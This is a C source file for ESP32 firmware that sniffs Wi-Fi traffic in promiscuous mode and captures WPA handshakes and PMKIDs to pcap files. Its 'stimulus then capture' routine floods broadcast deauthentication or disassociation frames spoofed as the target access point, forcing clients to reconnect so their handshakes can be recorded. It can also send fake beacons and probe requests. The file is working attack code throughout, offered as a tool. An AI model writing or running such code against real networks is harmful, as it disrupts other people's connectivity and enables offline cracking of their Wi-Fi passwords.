#include <string.h>
#include "capture.h"
#include "wifi_mgr.h"
#include "pcap.h"
#include "esp_wifi.h"
#include "app_log.h"
#include "esp_log.h"
#include "esp_random.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

static const char *TAG = "capture";
static uint8_t s_bssid[6];
static bool s_has_bssid = false;
static volatile bool s_run = false;
static volatile bool s_smart = false;
static TaskHandle_t s_dc_task = NULL;
static volatile bool s_dc_run = false;
static TaskHandle_t s_mon_task = NULL;

static volatile bool s_hs_complete = false;
static volatile uint8_t s_hs_m1 = 0, s_hs_m2 = 0, s_hs_m3 = 0, s_hs_m4 = 0;
static volatile uint32_t s_hs_last_eapol_ms = 0;

static void start_auto_stop_monitor(void);

static inline uint16_t u16(const uint8_t *p){ return p[0] | ((uint16_t)p[1]<<8); }
static inline bool is_bcast(const uint8_t *m){ return m[0]==0xff&&m[1]==0xff&&m[2]==0xff&&m[3]==0xff&&m[4]==0xff&&m[5]==0xff; }

static bool matches_bssid(const uint8_t *frame)
{
    if (!s_has_bssid) return true;
    const uint8_t *a1 = frame + 4;  // addr1
    const uint8_t *a2 = frame + 10; // addr2
    const uint8_t *a3 = frame + 16; // addr3
    return memcmp(a1,s_bssid,6)==0 || memcmp(a2,s_bssid,6)==0 || memcmp(a3,s_bssid,6)==0 || is_bcast(a1);
}

static void parse_eapol(const uint8_t *p, uint16_t len)
{
    int off = -1;
    int candidates[] = {24+8, 26+8, 30+8, 24, 30};
    for (size_t i=0;i<sizeof(candidates)/sizeof(candidates[0]);i++){
        int o=candidates[i];
        if (o+2 < len && p[o]==0x88 && p[o+1]==0x8e) { off=o; break; }
    }
    if (off < 0) return;
    app_state_get()->eapol_count++;
    s_hs_last_eapol_ms = xTaskGetTickCount() * portTICK_PERIOD_MS;

    for (int i = off; i + 8 < len; i++) {
        if (p[i]==0xdd && p[i+2]==0x00 && p[i+3]==0x0f && p[i+4]==0xac && p[i+5]==0x04) {
            app_state_get()->pmkid_count++;
            s_hs_complete = true;
            app_log("capture: PMKID captured");
            ESP_LOGW(TAG, "PMKID candidate seen (count=%u)", (unsigned)app_state_get()->pmkid_count);
            break;
        }
    }

    /* EAPOL-Key message number heuristic */
    if (off + 100 < (int)len && p[off+3] == 0x03) {
        uint16_t ki = ((uint16_t)p[off+7] << 8) | p[off+8];
        uint16_t kdl = ((uint16_t)p[off+99] << 8) | p[off+100];
        bool ack = (ki & 0x0080) != 0;
        bool mic = (ki & 0x0100) != 0;
        bool install = (ki & 0x0040) != 0;
        bool secure = (ki & 0x0200) != 0;
        if (ack && !mic) { s_hs_m1 = 1; app_log("capture: EAPOL M1"); }
        else if (!ack && mic && !secure && !install) { s_hs_m2 = 1; app_log("capture: EAPOL M2"); }
        else if (ack && mic && install) { s_hs_m3 = 1; app_log("capture: EAPOL M3"); }
        else if (!ack && mic && secure) { s_hs_m4 = 1; app_log("capture: EAPOL M4"); }
        else if (!ack && mic && kdl > 0) { s_hs_m2 = 1; app_log("capture: EAPOL M2?"); }
        else if (ack && mic) { s_hs_m3 = 1; app_log("capture: EAPOL M3?"); }

        if ((s_hs_m1 && s_hs_m2 && s_hs_m3) || (s_hs_m1 && s_hs_m2 && s_hs_m4)) {
            s_hs_complete = true;
            app_log("capture: 4-way handshake captured (M1=%u M2=%u M3=%u M4=%u)", s_hs_m1,s_hs_m2,s_hs_m3,s_hs_m4);
        }
    }
    ESP_LOGI(TAG, "EAPOL frame captured (total=%u)", (unsigned)app_state_get()->eapol_count);
}

static void capture_cb(void *buf, wifi_promiscuous_pkt_type_t type)
{
    if (!s_run) return;
    const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
    const uint8_t *p = pkt->payload;
    uint16_t len = pkt->rx_ctrl.sig_len;
    if (len < 24) return;
    if (!matches_bssid(p)) return;

    uint16_t fc = u16(p);
    uint8_t ftype = (fc >> 2) & 0x3;
    bool is_data = (ftype == 2);
    bool maybe_eapol = false;
    if (is_data) {
        for (int i = 24; i + 2 < (int)len && i < 60; i++) {
            if (p[i] == 0x88 && p[i+1] == 0x8e) { maybe_eapol = true; break; }
        }
    }
    uint8_t st = (fc >> 4) & 0xf;
    bool mgmt_keep = (ftype == 0) && (st==8 || st==4 || st==5 || st==0 || st==1 || st==2 || st==3 || st==11);

    if (s_smart) {
        /* Smart capture (SPIFFS-friendly): save ONLY EAPOL frames.
         * This keeps the pcap tiny and focused on handshakes/PMKID. */
        if (maybe_eapol) {
            if (pcap_is_open()) pcap_write_packet(p, len, pkt->rx_ctrl.rssi);
            parse_eapol(p, len);
        }
        return;
    }

    // Normal capture: save EAPOL + adjacent mgmt (beacon/probe/auth/assoc) for target
    if (maybe_eapol || mgmt_keep) {
        if (pcap_is_open()) pcap_write_packet(p, len, pkt->rx_ctrl.rssi);
    }
    if (maybe_eapol) parse_eapol(p, len);
}

static esp_err_t capture_start_internal(const uint8_t bssid[6], uint8_t channel, pcap_sink_t sink, int fd, bool smart)
{
    if (s_run) capture_stop();
    s_run = false;
    s_smart = smart;
    s_hs_complete = false;
    s_hs_m1 = s_hs_m2 = s_hs_m3 = s_hs_m4 = 0;
    s_hs_last_eapol_ms = 0;
    if (bssid) { memcpy(s_bssid, bssid, 6); s_has_bssid = true; memcpy(app_state_get()->target_bssid, bssid, 6); app_state_get()->has_target = true; }
    else { s_has_bssid = false; app_state_get()->has_target = false; }

    if (sink != PCAP_SINK_NONE) {
        esp_err_t perr;
        if (sink == PCAP_SINK_SERIAL) {
            perr = pcap_open_serial();
            if (perr == ESP_OK) strncpy(app_state_get()->pcap_file, "(serial)", sizeof(app_state_get()->pcap_file)-1);
        } else if (sink == PCAP_SINK_SOCKET) {
            perr = pcap_open_socket(fd);
            if (perr == ESP_OK) strncpy(app_state_get()->pcap_file, "(tcp)", sizeof(app_state_get()->pcap_file)-1);
        } else {
            char path[64];
            snprintf(path, sizeof(path), CAPTURE_DIR "/%s_%u.pcap", smart ? "hs" : "eapol", (unsigned)esp_log_timestamp());
            perr = pcap_open_file(path);
            if (perr == ESP_OK) strncpy(app_state_get()->pcap_file, path, sizeof(app_state_get()->pcap_file)-1);
        }
        if (perr != ESP_OK) {
            if (sink != PCAP_SINK_SERIAL) app_log("capture: pcap open failed (%s)", esp_err_to_name(perr));
            s_smart = false;
            return perr;
        }
        app_state_get()->pcap_packets = 0;
    } else {
        app_state_get()->pcap_file[0] = 0;
        app_state_get()->pcap_packets = 0;
    }
    app_state_get()->eapol_count = 0;
    app_state_get()->pmkid_count = 0;
    wifi_mgr_set_channel(channel);
    s_run = true;
    app_state_get()->capturing = true;
    app_state_get()->mode = MODE_CAPTURE;
    bool quiet = (sink == PCAP_SINK_SERIAL);
    char bs[18]="-"; if(s_has_bssid) bssid_to_str(s_bssid,bs,sizeof(bs));
    if (!quiet) {
        app_log("capture: %sstarted ch=%u target=%s (EAPOL/handshake only=%s)", smart?"smart ":"", channel, bs, smart?"yes":"no");
        ESP_LOGI(TAG, "capture start smart=%d ch=%u target=%d", smart, channel, s_has_bssid);
    }
    esp_err_t err = wifi_mgr_start_promisc(capture_cb);
    if (err != ESP_OK) {
        if (!quiet) app_log("capture: promisc start failed: %s", esp_err_to_name(err));
        capture_stop();
        return err;
    }
    start_auto_stop_monitor();
    return ESP_OK;
}

esp_err_t capture_start(const uint8_t bssid[6], uint8_t channel, bool write_pcap)
{
    return capture_start_internal(bssid, channel, write_pcap ? PCAP_SINK_FILE : PCAP_SINK_NONE, -1, false);
}

esp_err_t capture_start_smart(const uint8_t bssid[6], uint8_t channel)
{
    return capture_start_internal(bssid, channel, PCAP_SINK_FILE, -1, true);
}

esp_err_t capture_start_serial(const uint8_t bssid[6], uint8_t channel)
{
    return capture_start_internal(bssid, channel, PCAP_SINK_SERIAL, -1, false);
}

esp_err_t capture_start_socket(int fd, const uint8_t bssid[6], uint8_t channel)
{
    return capture_start_internal(bssid, channel, PCAP_SINK_SOCKET, fd, false);
}

static void auto_stop_task(void *arg)
{
    (void)arg;
    /* wait for handshake/pmkid then stop capture and save */
    while (s_run && app_state_get()->capturing) {
        if (s_hs_complete) {
            /* give a moment for M4 / extra frames */
            uint32_t start = xTaskGetTickCount() * portTICK_PERIOD_MS;
            while (s_run && app_state_get()->capturing && ((xTaskGetTickCount()*portTICK_PERIOD_MS) - start) < 1500) {
                vTaskDelay(pdMS_TO_TICKS(100));
            }
            if (s_run && app_state_get()->capturing) {
                app_log("capture: handshake/PMKID complete - auto-stopping and saving");
                capture_stop();
            }
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(200));
    }
    s_mon_task = NULL;
    vTaskDelete(NULL);
}

static void start_auto_stop_monitor(void)
{
    if (s_mon_task) return;
    xTaskCreate(auto_stop_task, "capmon", 3072, NULL, 4, &s_mon_task);
}

bool capture_handshake_complete(void) { return s_hs_complete; }

esp_err_t capture_stop(void)
{
    bool was_dc = s_dc_run;
    s_dc_run = false;
    s_run = false;
    wifi_mgr_stop_promisc();
    bool was_serial = (pcap_sink() == PCAP_SINK_SERIAL);
    bool was_smart = s_smart;
    uint32_t pkts = app_state_get()->pcap_packets;
    uint32_t eap = app_state_get()->eapol_count;
    uint32_t pmk = app_state_get()->pmkid_count;
    uint32_t drops = pcap_dropped();
    pcap_close();
    s_smart = false;
    app_state_get()->capturing = false;
    if (was_dc) {
        app_state_get()->active = false;
    }
    if (app_state_get()->mode == MODE_CAPTURE || (was_dc && app_state_get()->mode == MODE_ACTIVE)) app_state_get()->mode = MODE_IDLE;
    if (!was_serial) {
        app_log("capture: stopped%s eapol=%u pmkid=%u pkts=%u drops=%u%s", was_smart?" (smart)":"", (unsigned)eap, (unsigned)pmk, (unsigned)pkts, (unsigned)drops, s_hs_complete?" [HANDSHAKE/PMKID]":"");
        ESP_LOGI(TAG, "capture stopped smart=%d eapol=%u pmkid=%u drops=%u complete=%d", was_smart, (unsigned)eap, (unsigned)pmk, (unsigned)drops, (int)s_hs_complete);
    }
    return ESP_OK;
}



typedef struct {
    cap_stim_mode_t mode;
    uint8_t bssid[6];
    uint8_t channel;
    int stim_sec;
    int capture_sec;
    char ssid[33];
} stim_cfg_t;
static stim_cfg_t s_sc;

static void build_deauth_frame(uint8_t *f, size_t *len, const uint8_t bssid[6], const uint8_t dst[6])
{
    memset(f, 0, 26);
    f[0] = 0xc0; f[1] = 0x00;
    memcpy(f+4, dst, 6); memcpy(f+10, bssid, 6); memcpy(f+16, bssid, 6);
    f[24] = 0x07; f[25] = 0x00;
    *len = 26;
}

static void build_disassoc_frame(uint8_t *f, size_t *len, const uint8_t bssid[6], const uint8_t dst[6])
{
    memset(f, 0, 26);
    f[0] = 0xa0; f[1] = 0x00; /* disassoc */
    memcpy(f+4, dst, 6); memcpy(f+10, bssid, 6); memcpy(f+16, bssid, 6);
    f[24] = 0x07; f[25] = 0x00;
    *len = 26;
}

static void random_mac_local(uint8_t mac[6]) { esp_fill_random(mac, 6); mac[0] = (mac[0] | 0x02) & 0xfe; }

static void build_beacon_frame(uint8_t *f, size_t *len, const char *ssid, uint8_t ch)
{
    uint8_t mac[6]; random_mac_local(mac);
    memset(f, 0, 160);
    f[0]=0x80; f[1]=0x00;
    memset(f+4, 0xff, 6);
    memcpy(f+10, mac, 6);
    memcpy(f+16, mac, 6);
    f[32]=0x64; f[33]=0x00;
    f[34]=0x01; f[35]=0x04;
    uint8_t *pp = f+36;
    uint8_t ssid_len = strlen(ssid); if (ssid_len>32) ssid_len=32;
    *pp++=0; *pp++=ssid_len; memcpy(pp, ssid, ssid_len); pp+=ssid_len;
    uint8_t rates[] = {0x82,0x84,0x8b,0x96,0x0c,0x18,0x30,0x48};
    *pp++=1; *pp++=sizeof(rates); memcpy(pp,rates,sizeof(rates)); pp+=sizeof(rates);
    *pp++=3; *pp++=1; *pp++=ch;
    *len = pp - f;
}

static void build_probe_req_frame(uint8_t *f, size_t *len, const char *ssid)
{
    uint8_t mac[6]; random_mac_local(mac);
    memset(f, 0, 128);
    f[0]=0x40; f[1]=0x00;
    memset(f+4, 0xff, 6);
    memcpy(f+10, mac, 6);
    memset(f+16, 0xff, 6);
    uint8_t *pp = f+24;
    uint8_t ssid_len = strlen(ssid); if (ssid_len>32) ssid_len=32;
    *pp++=0; *pp++=ssid_len; memcpy(pp, ssid, ssid_len); pp+=ssid_len;
    uint8_t rates[] = {0x82,0x84,0x8b,0x96,0x0c,0x18,0x30,0x48};
    *pp++=1; *pp++=sizeof(rates); memcpy(pp,rates,sizeof(rates)); pp+=sizeof(rates);
    *len = pp - f;
}

static const char *stim_name(cap_stim_mode_t m)
{
    switch(m){case CAP_STIM_DEAUTH:return "deauth"; case CAP_STIM_DISASSOC:return "disassoc"; case CAP_STIM_BEACON:return "beacon"; case CAP_STIM_PROBE:return "probe"; default:return "none";}
}

static void stimulus_then_capture_task(void *arg)
{
    (void)arg;
    stim_cfg_t cfg = s_sc;
    const uint8_t bcast[6] = {0xff,0xff,0xff,0xff,0xff,0xff};
    char bs[18]; bssid_to_str(cfg.bssid, bs, sizeof(bs));

    app_log("stimcap: phase 1 %s %ds ch=%u target=%s ssid='%s'", stim_name(cfg.mode), cfg.stim_sec, cfg.channel, bs, cfg.ssid);
    wifi_mgr_set_channel(cfg.channel);
    wifi_mgr_stop_promisc();

    TickType_t start = xTaskGetTickCount();
    uint32_t sent = 0;
    while (s_dc_run && (xTaskGetTickCount() - start) < pdMS_TO_TICKS(cfg.stim_sec * 1000)) {
        if (cfg.mode == CAP_STIM_DEAUTH || cfg.mode == CAP_STIM_DISASSOC) {
            uint8_t frame[26]; size_t flen=0;
            if (cfg.mode == CAP_STIM_DEAUTH) build_deauth_frame(frame, &flen, cfg.bssid, bcast);
            else build_disassoc_frame(frame, &flen, cfg.bssid, bcast);
            for (int i=0;i<20 && s_dc_run;i++) {
                esp_wifi_80211_tx(WIFI_IF_STA, frame, flen, false);
                sent++;
                vTaskDelay(pdMS_TO_TICKS(20));
            }
            vTaskDelay(pdMS_TO_TICKS(200));
        } else if (cfg.mode == CAP_STIM_BEACON) {
            char ssid[33];
            if (cfg.ssid[0]) snprintf(ssid,sizeof(ssid),"%s",cfg.ssid);
            else snprintf(ssid,sizeof(ssid),"ghost-%04x",(unsigned)(esp_random()&0xffff));
            uint8_t frame[160]; size_t flen=0; build_beacon_frame(frame,&flen,ssid,cfg.channel);
            esp_wifi_80211_tx(WIFI_IF_STA, frame, flen, false); sent++;
            vTaskDelay(pdMS_TO_TICKS(60));
        } else if (cfg.mode == CAP_STIM_PROBE) {
            char ssid[33];
            if (cfg.ssid[0]) snprintf(ssid,sizeof(ssid),"%s",cfg.ssid);
            else snprintf(ssid,sizeof(ssid),"ghost-%04x",(unsigned)(esp_random()&0xffff));
            uint8_t frame[128]; size_t flen=0; build_probe_req_frame(frame,&flen,ssid);
            esp_wifi_80211_tx(WIFI_IF_STA, frame, flen, false); sent++;
            vTaskDelay(pdMS_TO_TICKS(40));
        } else {
            break;
        }
    }
    app_log("stimcap: stimulus done mode=%s sent=%u, starting smart capture", stim_name(cfg.mode), (unsigned)sent);

    if (!s_dc_run) { app_state_get()->active = false; s_dc_task = NULL; vTaskDelete(NULL); return; }

    app_state_get()->active = false;
    esp_err_t err = capture_start_smart(cfg.bssid, cfg.channel);
    if (err != ESP_OK) {
        app_log("stimcap: capture start failed: %s", esp_err_to_name(err));
        s_dc_run = false;
        app_state_get()->active = false;
        app_state_get()->mode = MODE_IDLE;
        s_dc_task = NULL;
        vTaskDelete(NULL);
        return;
    }

    TickType_t cap_start = xTaskGetTickCount();
    while (s_dc_run && app_state_get()->capturing) {
        if ((xTaskGetTickCount() - cap_start) > pdMS_TO_TICKS(cfg.capture_sec * 1000)) break;
        if (capture_handshake_complete()) {
            /* allow a moment for final frames, auto_stop_task will also handle */
            vTaskDelay(pdMS_TO_TICKS(1500));
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(250));
    }

    if (app_state_get()->capturing) capture_stop();
    s_dc_run = false;
    app_state_get()->active = false;
    if (app_state_get()->mode == MODE_ACTIVE) app_state_get()->mode = MODE_IDLE;
    app_log("stimcap: finished eapol=%u pmkid=%u pkts=%u complete=%d", (unsigned)app_state_get()->eapol_count, (unsigned)app_state_get()->pmkid_count, (unsigned)app_state_get()->pcap_packets, (int)capture_handshake_complete());
    s_dc_task = NULL;
    vTaskDelete(NULL);
}

esp_err_t capture_start_stimulus_then_smart(cap_stim_mode_t mode, const uint8_t bssid[6], uint8_t channel,
                                            const char *ssid, int stim_sec, int capture_sec)
{
    if (!bssid) return ESP_ERR_INVALID_ARG;
    if (s_dc_run || s_run) return ESP_ERR_INVALID_STATE;
    if (mode <= CAP_STIM_NONE || mode > CAP_STIM_PROBE) return ESP_ERR_INVALID_ARG;
    if (stim_sec <= 0) stim_sec = 60;
    if (stim_sec > 180) stim_sec = 180;
    if (capture_sec <= 0) capture_sec = 120;
    if (capture_sec > 600) capture_sec = 600;
    memset(&s_sc, 0, sizeof(s_sc));
    s_sc.mode = mode;
    memcpy(s_sc.bssid, bssid, 6);
    s_sc.channel = channel ? channel : 1;
    s_sc.stim_sec = stim_sec;
    s_sc.capture_sec = capture_sec;
    if (ssid) { strncpy(s_sc.ssid, ssid, sizeof(s_sc.ssid)-1); }
    s_dc_run = true;
    app_state_get()->active = true;
    app_state_get()->mode = MODE_ACTIVE;
    if (xTaskCreate(stimulus_then_capture_task, "stimcap", 4096, NULL, 5, &s_dc_task) != pdPASS) {
        s_dc_run = false;
        app_state_get()->active = false;
        app_state_get()->mode = MODE_IDLE;
        return ESP_ERR_NO_MEM;
    }
    return ESP_OK;
}

esp_err_t capture_start_deauth_then_smart(const uint8_t bssid[6], uint8_t channel, int deauth_sec, int capture_sec)
{
    return capture_start_stimulus_then_smart(CAP_STIM_DEAUTH, bssid, channel, NULL, deauth_sec, capture_sec);
}
